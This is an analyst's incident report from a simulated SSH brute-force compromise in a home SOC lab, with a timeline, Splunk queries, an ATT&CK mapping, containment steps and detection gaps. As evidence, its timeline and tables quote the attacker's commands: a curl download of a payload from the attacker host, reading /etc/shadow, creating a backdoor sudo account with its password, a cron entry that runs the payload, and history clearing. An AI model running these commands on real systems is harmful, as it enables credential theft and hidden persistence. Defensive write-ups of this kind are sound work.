# Incident Report: INC-2026-001 SSH brute force leading to root-level compromise and backdoor account on web-srv-01

> **Lab context:** I ran this simulated attack in my home SOC lab (Docker: Splunk Enterprise, a Linux SSH
> server with a Splunk Universal Forwarder, a benign admin workstation and an attacker box). The attack was
> scripted (`attacker/scenarios/run_all.sh`). Every timestamp, count, command and query result below is real
> data taken from the lab's Splunk and from the victim host.

| Field | Value |
|---|---|
| Incident ID | INC-2026-001 |
| Analyst | Adarsh Ranjan Nayak |
| Date detected (UTC) | 2026-12-08 14:55:00 (scheduled alerts) |
| Detection / alert | All five Linux alerts fired at 14:55:00. The highest-fidelity one is **SOC - L2 - Successful login after brute force**. The others: L1 SSH brute force, L3 Username enumeration / password spraying, L4 Local account created or added to sudo group, L5 Suspicious commands in SSH sessions |
| Severity | **Critical**: confirmed root-equivalent access, credential theft and active persistence |
| Status | Open, escalated for containment (see section 6) |
| Verdict | **True positive** |
| Affected hosts | `web-srv-01` (172.28.0.20) |
| Affected accounts | `bob` (password guessed; member of `sudo`), `sysupdate` (created by the attacker, member of `sudo`). Every local password hash was exposed through `/etc/shadow`. |
| Attacker indicators (IOCs) | see table below |

| IOC type | Value | Notes |
|---|---|---|
| Source IP | `172.28.0.66` | All recon, brute force and logins came from this IP |
| URL | `http://172.28.0.66:8000/update.sh` | Payload download (attacker-hosted Python web server) |
| File | `/tmp/.update.sh` (owner `bob`, 42 bytes) | SHA-256 `4e3a68cc957d68c2ef0d5e74041baa896139b7d92ab5f743b93e270480dc35a3` |
| Account | `sysupdate` (UID 1004, member of `sudo`) | Backdoor account. Its password was set to `Backd00r!` |
| Persistence | crontab for `bob`: `*/10 * * * * /tmp/.update.sh` | Ran at 15:00:01 UTC |
| Behaviour | 4 parallel SSH authentication sessions; 8 non-existent usernames | Signature of an automated tool (Hydra-style) |

---

## 1. Summary

On 2026-12-08, between 14:52:55 and 14:53:31 UTC (36 seconds in total), the host **172.28.0.66** did the following against `web-srv-01`:

1. Probed the SSH service.
2. Sprayed one password across 10 common usernames.
3. Brute-forced the account **bob**. The correct password, `sunshine1`, was entry 19 of a 20-word list; the brute force took 13 seconds.
4. Logged in as bob and used bob's `sudo` rights to:
   - read `/etc/shadow`;
   - download a payload to `/tmp/.update.sh`;
   - create a backdoor admin account `sysupdate`;
   - schedule the payload in cron every 10 minutes;
   - clear bob's shell history.

All five Linux detections fired at **14:55:00 UTC, 96 seconds after the first successful login**. The cron job ran the payload at 15:00:01, and the payload was still running at 15:05 UTC.

The attacker tried to cover their tracks with `history -c` and `rm ~/.bash_history`. This failed to hide anything, because every command had already been shipped to the SIEM in real time.

**Verdict: true positive. Severity: Critical.** Containment and a host rebuild are recommended.

## 2. Timeline (UTC, 2026-12-08)

| Time | Phase (ATT&CK) | Event | Evidence |
|---|---|---|---|
| 14:52:55.390 | Reconnaissance (T1046) | One SSH connection from 172.28.0.66 opened and closed without trying to authenticate. This is consistent with a service/version scan (`nmap -sV`) grabbing the SSH banner. | `auth.log` sshd[137]: `Connection from 172.28.0.66 ...` / `Connection closed by 172.28.0.66` |
| 14:53:00.592 | Credential Access (T1110.003) | Password spray begins: 10 usernames tried with one password over 4 parallel connections. 8 of the usernames do not exist on the host (`admin, oracle, test, postgres, deploy, git, user, ftp`). `root` and `ubuntu` exist but failed. | L3 alert: 8 distinct invalid users |
| 14:53:10.148 | Credential Access (T1110.001) | Brute force against `bob` begins, again with 4 parallel sessions | L1 alert: 29 failures from one IP in a 5-minute window |
| **14:53:23.572** | **Initial Access (T1078.003)** | **`Accepted password for bob from 172.28.0.66`** after 19 failed attempts on bob. A few in-flight attempts from the other threads failed until 14:53:26. | L2 alert: 29 failures followed by a success from the same IP |
| 14:53:29.875 | Initial Access (T1078.003) | New SSH session as `bob`: the hands-on-keyboard session | `sshd[229]: Accepted password for bob` |
| 14:53:29.946 | Discovery (T1033, T1082, T1087.001) | `whoami`, `id`, `uname -a`, `cat /etc/passwd \| grep -v nologin` | L5 (bash audit) |
| 14:53:30.002 | Discovery (T1069.001) | `sudo -l` (check sudo rights). This failed: no TTY. | `sudo: pam_unix(sudo:auth): conversation failed` |
| 14:53:30.076 | Credential Access (T1003.008) | `sudo cat /etc/shadow` run as root | `sudo: bob : USER=root ; COMMAND=/usr/bin/cat /etc/shadow` |
| 14:53:30.086 | Command and Control (T1105) | `curl -s http://172.28.0.66:8000/update.sh -o /tmp/.update.sh`, then `chmod +x` | L5 |
| 14:53:30.168 | Persistence (T1136.001) | `sudo useradd -m -s /bin/bash sysupdate` creates UID 1004 | `useradd[315]: new user: name=sysupdate, UID=1004` (L4) |
| 14:53:30.250 | Persistence (T1098) | Password set for `sysupdate` via `chpasswd` | `chpasswd[337]: password changed for sysupdate` (L4) |
| 14:53:30.286 | Privilege Escalation / Persistence (T1098) | `sysupdate` added to the `sudo` group | `usermod[352]: add 'sysupdate' to group 'sudo'` (L4) |
| 14:53:30.309 | Persistence (T1053.003) | Bob's crontab replaced: `*/10 * * * * /tmp/.update.sh` | `crontab[366]: (bob) REPLACE (bob)` (L5) |
| 14:53:30.318 | Defense Evasion (T1070.003) | `history -c`, then `rm -f ~/.bash_history` | L5. `~/.bash_history` is confirmed deleted on the host. |
| 14:53:30.598 | Persistence check (T1078.003) | Backdoor tested: `sysupdate` logs in from 172.28.0.66 and runs `id` | `Accepted password for sysupdate` (L2 compromised_users = `bob sysupdate`) |
| **14:55:00** | **Detection** | L1, L2, L3, L4 and L5 all fire on their 5-minute schedule | `index=_audit action=alert_fired` |
| 15:00:01.091 | Execution (T1053.003) | Cron runs the payload as `bob` | `CRON[445]: (bob) CMD (/tmp/.update.sh)` |
| 15:05:01 | Detection | Searches re-run and still match, but suppression (30 minutes) prevents duplicate alerts | scheduler log |
| 15:05:36 | Live response | Payload still running: PIDs 445 (`sh -c`), 446 (`/bin/sh /tmp/.update.sh`) and 447 (`sleep 3600`), all owned by `bob` | `ps` on the host |

Key times:
- **Attack duration:** 36 seconds, from the first probe to the verified backdoor.
- **Time to detect:** 96 seconds from initial access (14:53:23.572) to the alert (14:55:00).

## 3. Investigation

**What triggered it and why it matters.** L1, brute force alone, is common noise on any SSH server exposed to the internet. **L2 is what makes this an incident.** It correlates many failures and then a success *from the same source IP, in that order*, which means the attacker most likely guessed a real password. L4 and L5 confirmed hands-on-keyboard activity within seconds of that login.

**Questions asked and the queries used** (all against `index=linux`):

1. *Did the brute force succeed, and for which accounts?* `| savedsearch "SOC - L2 - Successful login after brute force"` returned `src_ip=172.28.0.66`, 29 failures, 3 successes and `compromised_users = bob sysupdate`.
2. *Spraying or targeted guessing?* The breakdown of failures for that IP:
   ```spl
   index=linux sourcetype=linux_secure src_ip="172.28.0.66" ("Failed password" OR "Accepted password" OR "Invalid user")
   | eval kind=case(searchmatch("Accepted"),"accepted", searchmatch("Invalid user") AND NOT searchmatch("Failed"),"invalid_user_probe", true(),"failed_password")
   | stats count dc(user) AS users values(user) AS user_list values(invalid_user) AS invalid BY kind
   ```
   It showed 10 users tried once each (a spray), then 19 attempts focused on `bob` (a brute force).
3. *What did the attacker do after logging in?* Every command from the attacker's sessions, in order:
   ```spl
   index=linux sourcetype=linux:bash_audit src_ip="172.28.0.66" | table _time user command | sort _time
   ```
4. *Were accounts or privileges changed?* `| savedsearch "SOC - L4 - Local account created or added to sudo group"` showed `sysupdate` created, given a password and added to `sudo`, all through `sudo` by `bob`.
5. *Is there persistence, and has it run?*
   ```spl
   index=linux sourcetype=linux:cron (crontab OR CMD) | table _time _raw
   ```
   It showed `(bob) REPLACE (bob)` at 14:53:30 and `(bob) CMD (/tmp/.update.sh)` at 15:00:01. The persistence was active.
6. *Is any other source involved? Was this a false positive?* Every other source IP for the same period:
   ```spl
   index=linux sourcetype=linux_secure src_ip=* | stats count(eval(action="failure")) AS failures count(eval(action="success")) AS successes values(user) AS users BY src_ip
   ```
   This returned two sources:
   - **172.28.0.66**: 38 failure events (29 failed passwords plus 9 "Invalid user" probes) and 3 successes.
   - **172.28.0.30** (the admin workstation `admin-ws`): user `alice`, 1 failed and 5 successful logins.

   The 172.28.0.30 activity matches a known admin occasionally mistyping a password. It made no account or privilege changes and is under the L1 threshold, so it was ruled out as **benign**.
7. *Full attacker timeline in one view:* the saved search `SOC - INVESTIGATION_timeline` combines auth, sudo, account and command events into one sorted list. It is noisy (see the gaps in section 7), so the timeline in section 2 was built from queries 1–5.

Live checks on the host were read-only: `crontab -l -u bob`, `id sysupdate`, `getent group sudo`, `ps`, `sha256sum /tmp/.update.sh`. They confirmed that the persistence and the backdoor were still present.

**Why this is a true positive and not a false positive:**
- The failures were spread across 11 usernames, 8 of which don't exist. That is a wordlist, not a person who forgot their password.
- There were 4 simultaneous authentication sessions, which is how automated tools work.
- The successful login was followed within 6 seconds by discovery commands, a `/etc/shadow` read, a new admin account, cron persistence and history clearing.
- No change ticket or admin explains any of it. The real admin (`alice`) works from a different IP and did nothing similar.

**Note on anti-forensics:** the attacker cleared the shell history. On the host itself that evidence is gone: `~/.bash_history` no longer exists. But every command had already been sent via syslog and the Universal Forwarder to Splunk in real time. **Centralised logging defeated local log tampering.**

## 4. MITRE ATT&CK mapping

| Tactic | Technique | Evidence |
|---|---|---|
| Reconnaissance / Discovery | T1046 Network Service Discovery | SSH banner probe at 14:52:55. The ping sweep was not visible (see the gaps in section 7). |
| Credential Access | T1110.003 Password Spraying | 10 usernames × 1 password (L3) |
| Credential Access | T1110.001 Password Guessing | 19 attempts on `bob` (L1) |
| Initial Access, Persistence | T1078.003 Valid Accounts: Local Accounts | `Accepted password for bob`, later `for sysupdate` (L2) |
| Execution | T1059.004 Unix Shell | Commands run over SSH (bash audit) |
| Discovery | T1033 System Owner/User Discovery, T1082 System Information Discovery, T1087.001 Local Account Discovery, T1069.001 Local Groups (`sudo -l`) | `whoami`, `id`, `uname -a`, `cat /etc/passwd`, `sudo -l` |
| Privilege Escalation | T1548.003 Sudo and Sudo Caching | `bob` is in `sudo`; every privileged command ran through `sudo -S` |
| Credential Access | T1003.008 /etc/passwd and /etc/shadow | `sudo cat /etc/shadow` |
| Command and Control | T1105 Ingress Tool Transfer | `curl http://172.28.0.66:8000/update.sh` |
| Persistence | T1136.001 Create Account: Local Account | `useradd sysupdate` (L4) |
| Persistence / Privilege Escalation | T1098 Account Manipulation | `chpasswd`, `usermod -aG sudo sysupdate` (L4) |
| Persistence, Execution | T1053.003 Scheduled Task/Job: Cron | crontab entry; ran at 15:00:01 |
| Defense Evasion | T1070.003 Clear Command History | `history -c`, `rm ~/.bash_history` |

## 5. Impact

- **Full administrative control of `web-srv-01`.** `bob` is in the `sudo` group, so knowing bob's password is effectively knowing root's.
- **Credential exposure:** every local password hash (`root`, `ubuntu`, `alice`, `bob`) was read from `/etc/shadow`. Weak passwords can be cracked offline, so treat all local passwords on this host as compromised, along with any reused elsewhere.
- **Two attacker-controlled admin routes:** bob's password and the `sysupdate` account.
- **Active persistence:** a cron job runs an attacker-supplied file every 10 minutes. In this lab the payload is a harmless placeholder (an endless `sleep`). In a real attack this is where a C2 implant or a cryptominer would run.
- **Not observed:** lateral movement to other hosts, or data exfiltration. *Limitation:* the lab has no network sensor (no NetFlow, Zeek or Suricata), so outbound traffic could not be fully ruled out.

## 6. Containment, eradication and recovery

Status: **recommended**. In this L1 report these actions are escalated to incident response / system owners. Run them in this order.

**Before changing anything, preserve evidence:**
copy `/tmp/.update.sh` and record its hash, then save the output of `crontab -l -u bob`, `ps -ef`, `getent passwd`, `getent group sudo`, `/var/log/endpoint/*`, and the Splunk results from section 3.

**Containment (stop the attacker now):**
```bash
iptables -I INPUT -s 172.28.0.66 -j DROP                  # or block at the network firewall
usermod -L -e 1 sysupdate && passwd -l bob                # lock both accounts
pkill -KILL -u sysupdate; pkill -KILL -u bob              # kill their sessions and the running payload
```

**Eradication (remove what the attacker left behind):**
```bash
crontab -r -u bob                                         # remove the cron persistence
rm -f /tmp/.update.sh                                     # after the evidence copy above
gpasswd -d sysupdate sudo && userdel -r sysupdate         # remove the backdoor account
```
Then hunt for other persistence the attacker may have added without it showing in the logs:
- `/etc/cron*` and `/var/spool/cron/`
- every user's `~/.ssh/authorized_keys`
- `/etc/sudoers` and `/etc/sudoers.d/`
- systemd units
- new SUID binaries
- accounts with UID 0

**Recovery:**
- Root-level access was obtained, so the safest recovery is to **rebuild the host from a known-good image** rather than trust a cleanup.
  In this lab: `docker compose up -d --force-recreate web-srv-01`.
- Reset every local password (the hashes were stolen) and give `bob` a strong new one.
- Watch for any return of the IOCs (`172.28.0.66`, logins as `sysupdate`, `/tmp/.update.sh`) for at least 30 days.

## 7. Recommendations / lessons learned

**Root cause:** an SSH server that accepts passwords from any IP, plus a weak, wordlist-guessable password (`sunshine1`), on an account with full `sudo` rights.

**Preventive controls:**
1. **Key-only SSH** (`PasswordAuthentication no`). This alone would have stopped the entire attack chain.
2. **MFA** for any SSH that still needs passwords.
3. **Restrict SSH by source:** allow only the admin network or bastion (here 172.28.0.30); rate-limit with `fail2ban` / `MaxAuthTries`.
4. **Password policy:** minimum length plus a check against breached-password lists (`pam_pwquality`).
5. **Least privilege:** a developer account (`bob`) should not be in `sudo`. Grant specific commands through `sudoers` instead.

**Detection gaps found during this investigation, and fixes:**
| Gap | Fix |
|---|---|
| The ping sweep and port scan were almost invisible (one sshd log line), because there is no network telemetry | Add Zeek or Suricata, plus a port-scan detection |
| The cron job executing `/tmp/.update.sh` did not trigger any alert, even though `linux:cron` data is indexed | New rule: cron `CMD` running from `/tmp`, `/dev/shm` or hidden files. **Done:** rule L6, added 2026-12-11. On a re-run of the attack it matched the payload's first execution (19:10:01 UTC). |
| `cat /etc/passwd` (account discovery) is not covered by L5 | Add a T1087.001 pattern to L5 |
| Alerts run every 5 minutes, so time to detect can be up to 5 minutes | Run L2 (the highest fidelity) every minute or in real time |
| The command audit log stored the plaintext password (`echo "sunshine1"`) | Restrict access to `index=linux`; mask secrets at index time with `SEDCMD` |
| Command auditing uses a bash `DEBUG` trap, which `sh`, `bash --norc` or `scp` can bypass | In production use `auditd` (`execve` rules) or an EDR |
| L4 shows the sudo-group change twice (`usermod` logs both `group` and `shadow group`) | Remove the duplicate in the search |
| `SOC - INVESTIGATION_timeline` is not limited to the IP under investigation: it also pulls in every user's commands, and lists unrecognised auth lines (connects, disconnects) one raw row each | Limit command events to the IP, and group the connection noise |
